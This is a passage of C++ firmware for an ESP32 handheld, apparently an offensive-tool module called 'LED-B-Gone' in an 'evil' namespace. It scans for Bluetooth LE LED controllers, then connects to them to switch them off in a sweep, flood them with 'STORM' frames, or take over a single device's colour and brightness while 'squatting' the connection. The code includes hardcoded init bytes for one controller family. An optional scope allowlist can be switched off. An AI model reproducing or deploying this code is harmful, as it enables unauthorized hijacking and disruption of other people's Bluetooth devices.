      case Nav::SELECT: if (N) { startPanel(ctx); } break;
      default: break;
    }
    switch (ctx.key) {
      case 'o': if (N) { sweepIdx_ = 0; sweepOk_ = sweepKo_ = sweepSkip_ = 0; st_ = SWEEP; lg("OFF sweep start"); } break;
      case 's': if (N) startStorm(); break;
      case 'r': startScan(); break;
      case 'c':   // 'c' (in the stick PICKSET) opens Settings too: 'g' is outside it, so the
      case 'g': setSel_ = 0; setLast_ = -1; st_ = SETTINGS; break;  // Settings page was unreachable on every button board
      default: break;
    }
    return Tick::CONTINUE;
  }
  void drawTargets(Display& d) {
    using namespace ledbg;
    d.clear(theme().menuBg); int W = d.width();
    int N = (int)g_targets.size();
    char hr[20]; snprintf(hr, sizeof hr, "%d%s", N, g_scopeOn ? " SCOPE" : "");
    lbHeader(d, "LED-B-GONE", hr);
    if (N == 0) {
      d.setText(LB_GREY, theme().menuBg, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 50), "no LED target");
      d.setText(LB_GREY, theme().menuBg, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 74), "press 'r' to rescan");
      lbFooter(d, "ENT panel  o OFF  s STORM  r scan  g cfg"); d.flush(); return;
    }
    const int top = lay::px(d, 20), lh = lay::px(d, 17), maxRows = (d.height() - top - lay::px(d, 14)) / lh;
    int first = 0;
    if (N > maxRows) { first = sel_ - maxRows / 2; if (first < 0) first = 0;
      if (first > N - maxRows) first = N - maxRows; }
    for (int i = 0; i < maxRows && first + i < N; i++) {
      int idx = first + i, y = top + i * lh;
      const Target& x = g_targets[idx];
      bool on = (idx == sel_), live = attackable(x);
      if (on) d.fillRoundRect(lay::px(d, 1), y - lay::px(d, 1), W - lay::px(d, 2), lh - lay::px(d, 1), lay::px(d, 3), theme().menuSelBg);
      char nm[16]; snprintf(nm, sizeof nm, "%-11.11s", x.name.c_str());
      d.setText(on ? LB_WHITE : (live ? theme().menuTextUnfoc : LB_GREY), on ? theme().menuSelBg : theme().menuBg, lay::title(d));
      d.text(lay::px(d, 5), y + lay::px(d, 2), nm);
      lbChip(d, lay::rx(d, 128), y + lay::px(d, 1), FAM_LBL[x.fam], FAM_COL[x.fam]);
      lbBars(d, W - lay::px(d, 20), y + lay::px(d, 3), x.rssi);
    }
    lbFooter(d, "ENT panel  o OFF  s STORM  r scan  g cfg"); d.flush();
  }

  // --------- OFF SWEEP (one target per frame) ---------
  Tick runSweep(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    int N = (int)g_targets.size();
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { lg("OFF sweep aborted"); toBanner(ctx, "OFF sweep fini",
        (String("OK ") + sweepOk_ + "  KO " + sweepKo_ + "  skip " + sweepSkip_).c_str(), TXT_FOC, LIST); return Tick::CONTINUE; }
    if (sweepIdx_ >= N) {
      lg(String("OFF sweep done OK=") + sweepOk_ + " KO=" + sweepKo_ + " skip=" + sweepSkip_);
      toBanner(ctx, "OFF sweep fini",
        (String("OK ") + sweepOk_ + "  KO " + sweepKo_ + "  skip " + sweepSkip_).c_str(), TXT_FOC, LIST);
      return Tick::CONTINUE;
    }
    int W = d.width();
    d.clear(LB_BG);
    char hr[16]; snprintf(hr, sizeof hr, "%d/%d", sweepIdx_ + 1, N);
    lbHeader(d, "OFF SWEEP", hr);
    lbBar(d, lay::px(d, 8), lay::px(d, 24), W - lay::px(d, 16), lay::px(d, 12), (float)(sweepIdx_ + 1) / (float)N, LB_ACC);
    char nm[16]; snprintf(nm, sizeof nm, "%-12.12s", g_targets[sweepIdx_].name.c_str());
    d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 46), nm);
    lbChip(d, lay::px(d, 8), lay::px(d, 66), FAM_LBL[g_targets[sweepIdx_].fam], FAM_COL[g_targets[sweepIdx_].fam]);
    char ok[12], ko[12], sk[14];
    snprintf(ok, sizeof ok, "OK %d", sweepOk_); snprintf(ko, sizeof ko, "KO %d", sweepKo_); snprintf(sk, sizeof sk, "skip %d", sweepSkip_);
    d.setText(LB_OK, LB_BG, lay::title(d));  d.text(lay::px(d, 8), lay::px(d, 86), ok);
    d.setText(LB_BAD, LB_BG, lay::title(d)); d.text(lay::px(d, 70), lay::px(d, 86), ko);
    d.setText(LB_GREY, LB_BG, lay::title(d)); d.text(lay::rx(d, 140), lay::px(d, 86), sk);
    lbFooter(d, "DEL = stop"); d.flush();
    // do the work for this target (blocking)
    Target& t = g_targets[sweepIdx_];
    if (!attackable(t)) { sweepSkip_++; lg(String("skip ") + t.name); }
    else if (!doConnect(client_, t)) { sweepKo_++; lg(String("KO connect ") + t.name); }
    else {
      bool wrote = familyOff(client_, t);
      client_->disconnect();
      if (wrote) { sweepOk_++; lg(String("OFF sent -> ") + t.name); }
      else       { sweepKo_++; lg(String("KO char   -> ") + t.name); }
      delay(200);   // V1 inter-target pacing (4 x 50ms), only after a connect
    }
    sweepIdx_++;
    return Tick::CONTINUE;
  }

  // --------- STORM (one target burst per frame, round-robin) ---------
  void startStorm() {
    using namespace ledbg;
    stormIdx_.clear(); stormFrames_ = 0; stormCur_ = 0;
    for (int i = 0; i < (int)g_targets.size(); i++) if (attackable(g_targets[i])) stormIdx_.push_back(i);
    lg("STORM start");
    st_ = STORM;
  }
  Tick runStorm(Context& ctx) {
    using namespace ledbg;
    Display& d = ctx.display;
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { lg(String("STORM done frames=") + stormFrames_);
      toBanner(ctx, "STORM fini", (String(stormFrames_) + " trames").c_str(), TXT_FOC, LIST, 800); return Tick::CONTINUE; }
    if (stormIdx_.empty()) { toBanner(ctx, "STORM", "aucune cible dans le scope", color::Red, LIST, 1000); return Tick::CONTINUE; }
    Target& x = g_targets[stormIdx_[stormCur_ % stormIdx_.size()]];
    if (doConnect(client_, x)) {
      delay(150);
      BLERemoteCharacteristic* ch;
      if (x.fam == FAM_SP110E) {
        BLERemoteCharacteristic* e2 = findChar(client_, BLEUUID((uint16_t)0xFFE2));
        if (e2) { uint8_t i0[] = {0x01,0x00}; e2->writeValue(i0, 2, false); delay(50); }
        ch = findChar(client_, BLEUUID((uint16_t)0xFFE1));
        if (ch) { uint8_t i1[] = {0x01,0xB7,0xE3,0xD5}; ch->writeValue(i1, 4, false); delay(50); }
      } else ch = findChar(client_, writeUuidFor(x));
      if (ch) {
        for (int k = 0; k < 6; k++) {
          uint8_t buf[24]; int n = encStorm(x.fam, buf);
          if (n) { ch->writeValue(buf, n, false); stormFrames_++; }
          int W = d.width(); d.clear(LB_BG);
          char hr[8]; snprintf(hr, sizeof hr, "%c", lbSpin()); lb_spin++;
          lbHeader(d, "STORM", hr);
          char nm[12]; snprintf(nm, sizeof nm, "%-9.9s", x.name.c_str());
          d.setText(FAM_COL[x.fam], LB_BG, lay::big(d)); d.text(lay::px(d, 8), lay::px(d, 34), nm);
          lbChip(d, lay::px(d, 8), lay::px(d, 60), FAM_LBL[x.fam], FAM_COL[x.fam]);
          char fr[20]; snprintf(fr, sizeof fr, "frames: %u", (unsigned)stormFrames_);
          d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 82), fr);
          lbFooter(d, "DEL = stop"); d.flush();
          (void)W; delay(80);
          // V1 STORM aborts every frame (src/ledbgone.h:438), not just per-target. DEL = stop now.
          board().input->update();
          if (board().input->next() == Nav::BACK || board().input->nextChar() == '\b') {
            client_->disconnect();
            lg(String("STORM done frames=") + stormFrames_);
            toBanner(ctx, "STORM fini", (String(stormFrames_) + " trames").c_str(), TXT_FOC, LIST, 800);
            return Tick::CONTINUE;
          }
        }
      }
      client_->disconnect();
    }
    stormCur_++;
    if (stormIdx_.size() == 1) delay(80);
    return Tick::CONTINUE;
  }

  // --------- PANEL (hold one connection) ---------
  void startPanel(Context& ctx) {
    using namespace ledbg;
    Target& x = g_targets[sel_];
    lg(String("panel ") + x.name + " [" + FAM_LBL[x.fam] + "]");
    if (!doConnect(client_, x)) { toBanner(ctx, "Panel", "connexion echec", color::Red, LIST, 800); return; }
    delay(150);
    if (x.fam == FAM_SP110E) {
      BLERemoteCharacteristic* e2 = findChar(client_, BLEUUID((uint16_t)0xFFE2));
      BLERemoteCharacteristic* e1 = findChar(client_, BLEUUID((uint16_t)0xFFE1));
      if (e2) { uint8_t i0[] = {0x01,0x00}; e2->writeValue(i0,2,false); delay(50); }
      if (e1) { uint8_t i1[] = {0x01,0xB7,0xE3,0xD5}; e1->writeValue(i1,4,false); delay(50); }
    }
    pHue_ = 0; pBri_ = 0x80; pOn_ = true; pLast_ = "pret"; panelConnected_ = true;
    st_ = PANEL; drawPanel(ctx.display, x);
  }
  static void hsv(uint8_t hue, uint8_t& r, uint8_t& g, uint8_t& bl) {
    uint8_t s = hue / 43, f = (hue % 43) * 6;
    switch (s) { case 0: r=255; g=f; bl=0; break; case 1: r=255-f; g=255; bl=0; break;
                 case 2: r=0; g=255; bl=f; break; case 3: r=0; g=255-f; bl=255; break;
                 case 4: r=f; g=0; bl=255; break; default: r=255; g=0; bl=255-f; }
  }
  Tick runPanel(Context& ctx) {
    using namespace ledbg;
    Target& x = g_targets[sel_];
    if (!client_->isConnected()) { client_->disconnect(); lg("panel exit"); lastSel_ = -1; st_ = LIST; return Tick::CONTINUE; }
    if (ctx.nav == Nav::BACK || ctx.key == '\b') { client_->disconnect(); lg("panel exit"); lastSel_ = -1; st_ = LIST; return Tick::CONTINUE; }
    BLERemoteCharacteristic* ch = findChar(client_, writeUuidFor(x));
    bool redraw = false;
    auto send = [&](const char* lab, uint8_t* b, int n) {
      if (ch && n) { ch->writeValue(b, n, false); pLast_ = lab; lg(String("panel -> ") + lab); } };
    if (ctx.key == ' ' || ctx.nav == Nav::LEFT) {   // toggle on/off (LEFT = Nav alias for space on keyboard-less devices; SELECT/UP=bright, DOWN=colour are taken)
      pOn_ = !pOn_;
      if (!pOn_) { familyOff(client_, x); pLast_ = "OFF"; lg("panel -> OFF"); }
      else { uint8_t b[24]; int n = encColor(x.fam, b, 0xFF, 0xFF, 0xFF); send("ON(white)", b, n); }
      redraw = true;
    } else if (ctx.nav == Nav::DOWN) {          // V1 '.' = colour +
      pHue_ += 16; uint8_t r, g, bl; hsv(pHue_, r, g, bl);
      uint8_t b[24]; int n = encColor(x.fam, b, r, g, bl); send("couleur", b, n); redraw = true;
    } else if (ctx.nav == Nav::UP || ctx.nav == Nav::SELECT) {  // bright + (wraps); SELECT too so the 2-button StickS3 (no UP) can brighten
      pBri_ = (pBri_ >= 0xE0) ? 0x20 : pBri_ + 0x20;
      uint8_t b[24]; int n = encBright(x.fam, b, pBri_); send("lum", b, n); redraw = true;
    } else if (ctx.key == 'k') { pLast_ = "squat (connexion gardee)"; lg("panel squat"); redraw = true; }
    if (redraw) drawPanel(ctx.display, x);
    return Tick::CONTINUE;
  }
  void drawPanel(Display& d, ledbg::Target& x) {
    using namespace ledbg;
    BLERemoteCharacteristic* ch = findChar(client_, writeUuidFor(x));
    int W = d.width(); d.clear(LB_BG);
    lbHeader(d, "PANEL", ch ? "char OK" : "char KO");
    char nm[16]; snprintf(nm, sizeof nm, "%-13.13s", x.name.c_str());
    d.setText(LB_WHITE, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 22), nm);
    lbChip(d, lay::px(d, 8), lay::px(d, 44), FAM_LBL[x.fam], FAM_COL[x.fam]);
    { uint8_t r, g, bl; hsv(pHue_, r, g, bl);
      Color c = pOn_ ? rgb565(r, g, bl) : LB_GREY;
      d.fillRoundRect(W - lay::px(d, 34), lay::px(d, 42), lay::px(d, 26), lay::px(d, 14), lay::px(d, 3), c); d.drawRoundRect(W - lay::px(d, 34), lay::px(d, 42), lay::px(d, 26), lay::px(d, 14), lay::px(d, 3), LB_WHITE); }
    char st[28]; snprintf(st, sizeof st, "state: %s", pLast_.c_str());
    d.setText(pOn_ ? LB_OK : LB_BAD, LB_BG, lay::title(d)); d.text(lay::px(d, 8), lay::px(d, 66), st);
    d.setText(LB_GREY, LB_BG, lay::body(d)); d.text(lay::px(d, 8), lay::px(d, 92), d.width() < 240 ? "SPC on/off .col ;bri" : "SPACE on/off   . color   ; bright");
    lbFooter(d, "k = squat (hold link)   DEL = back"); d.flush();
  }

  // --------- SETTINGS ---------
  Tick runSettings(Context& ctx) {
    using namespace ledbg;
    const int NROWS = 2 + (FAM_COUNT - 1);
    Display& d = ctx.display;
    if (setSel_ != setLast_) { drawSettings(d, NROWS); setLast_ = setSel_; }
    if (ctx.key == '\b') ctx.nav = Nav::BACK;   // V1: physical DEL = back (footer says so)
    switch (ctx.nav) {
      case Nav::BACK:   lastSel_ = -1; st_ = LIST; return Tick::CONTINUE;
      case Nav::UP:     setSel_ = (setSel_ - 1 + NROWS) % NROWS; setLast_ = -1; break;
      case Nav::DOWN:   setSel_ = (setSel_ + 1) % NROWS; setLast_ = -1; break;
      case Nav::SELECT:
        if (setSel_ == 0) { g_scopeOn = !g_scopeOn; lg(String("scope=") + (g_scopeOn ? "ON" : "OFF")); }
        else if (setSel_ == 1) { g_rssiMin += 10; if (g_rssiMin > -40) g_rssiMin = -100; lg(String("rssiMin=") + g_rssiMin); }
        else { int fi = FAM_ELK + (setSel_ - 2); g_famEnabled[fi] = !g_famEnabled[fi]; lg(String("fam ") + FAM_LBL[fi] + "=" + g_famEnabled[fi]); }
        setLast_ = -1;
        break;
      default: break;
    }
    return Tick::CONTINUE;
  }
  void drawSettings(Display& d, int NROWS) {
    using namespace ledbg;
    d.clear(theme().menuBg); int W = d.width();
    lbHeader(d, "LED-B-GONE", "config");
    const int y0 = lay::px(d, 20), lh = lay::px(d, 16), rows = (d.height() - y0 - lay::px(d, 14)) / lh;
    int top = 0;
    if (setSel_ < top) top = setSel_; if (setSel_ >= top + rows) top = setSel_ - rows + 1;
    for (int r = 0; r < rows && top + r < NROWS; r++) {
      int i = top + r, y = y0 + r * lh; bool on = (i == setSel_);
      if (on) d.fillRoundRect(lay::px(d, 1), y - lay::px(d, 1), W - lay::px(d, 2), lh - lay::px(d, 1), lay::px(d, 3), theme().menuSelBg);
      if (i == 0) {
        d.setText(on ? LB_WHITE : theme().menuTextUnfoc, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), y + lay::px(d, 1), "Scope allowlist");
        d.setText(g_scopeOn ? LB_OK : LB_GREY, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(W - lay::px(d, 34), y + lay::px(d, 1), g_scopeOn ? "ON" : "OFF");
      } else if (i == 1) {
        d.setText(on ? LB_WHITE : theme().menuTextUnfoc, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(lay::px(d, 6), y + lay::px(d, 1), "RSSI min");
        char rb[12]; snprintf(rb, sizeof rb, "%d dBm", g_rssiMin);
        d.setText(LB_ACC, on ? theme().menuSelBg : theme().menuBg, lay::title(d)); d.text(W - lay::px(d, 52), y + lay::px(d, 1), rb);
      } else {
        int fi = FAM_ELK + (i - 2);
        lbChip(d, lay::px(d, 6), y + lay::px(d, 1), FAM_LBL[fi], FAM_COL[fi]);
        d.setText(g_famEnabled[fi] ? LB_OK : LB_GREY, on ? theme().menuSelBg : theme().menuBg, lay::title(d));
        d.text(W - lay::px(d, 34), y + lay::px(d, 1), g_famEnabled[fi] ? "on" : "off");
      }
    }
    lbFooter(d, "ENTER toggle   ; / . move   DEL back"); d.flush();
  }

  // --------- BANNER ---------
  Tick runBanner(Context& ctx) {
    drawBanner(ctx.display, b1_.c_str(), b2_.c_str(), bcol_);
    if (millis() >= bannerUntil_ || ctx.nav != Nav::NONE || ctx.key != 0) { lastSel_ = -1; st_ = bannerNext_; }
    return Tick::CONTINUE;
  }
};

}  // namespace evil

#else  // ---- EVIL_BLE_DISABLED and not Tab5 (Core2 / classic ESP32: no Bluedroid BT to fit IRAM) ----
#include "../../core/module.h"
namespace evil {
class LedBGoneModule : public Module {
 public:
  const char* name() const override { return "LED-B-Gone"; }
  uint32_t    caps() const override { return CAP_BLE | CAP_SD; }
  bool enter(Context&) override { return false; }  // BLE/BT unavailable on this board (IRAM budget)
  Tick loop(Context&) override { return Tick::DONE; }
};
}  // namespace evil
#endif  // BOARD_TAB5 / EVIL_BLE_DISABLED backend select
